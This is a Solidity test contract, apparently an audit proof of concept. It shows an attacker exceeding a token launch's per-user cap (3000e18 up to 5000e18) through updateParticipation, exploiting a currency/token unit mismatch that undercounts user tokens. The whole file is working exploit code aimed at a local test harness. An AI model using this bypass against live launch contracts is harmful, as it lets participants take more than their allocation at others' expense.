// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_666_L00_r1 is ExhibitHarness {
    bytes32 private constant GROUP_ID = keccak256("exploitGroup");
    bytes32 private constant PART_ID_1 = keccak256("exploitPart1");
    bytes32 private constant PART_ID_2 = keccak256("exploitPart2");
    bytes32 private constant USER_ID = keccak256("exploitUser");

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = user1;
        _attacker(attacker);
        _measureToken(address(currency));

        _createGroup();
        _approveAndParticipate(attacker, 1000e18);
        _updateToExceedMax(attacker, 5000e18);

        ParticipationInfo memory info = launch.getParticipationInfo(PART_ID_2);
        assertEq(info.tokenAmount, 5000e18, "token amount not set");
        assertGt(info.tokenAmount, 3000e18, "maxTokenAmountPerUser not exceeded");
        assertEq(
            launch.getUserTokensByLaunchGroup(GROUP_ID, USER_ID),
            2000e18,
            "userTokens should be undercounted due to currency/token unit mismatch"
        );
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 0.25e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.startPrank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _approveAndParticipate(address attacker, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PART_ID_1,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        currency.approve(address(launch), 2000e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateToExceedMax(address attacker, uint256 newTokenAmount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PART_ID_1,
            newLaunchParticipationId: PART_ID_2,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        bytes memory data = abi.encodeCall(Launch.updateParticipation, (req, sig));

        vm.startPrank(attacker);
        bool ok = _bypass(
            "updateParticipation exceeding maxTokenAmountPerUser",
            address(launch),
            data
        );
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
    }
}
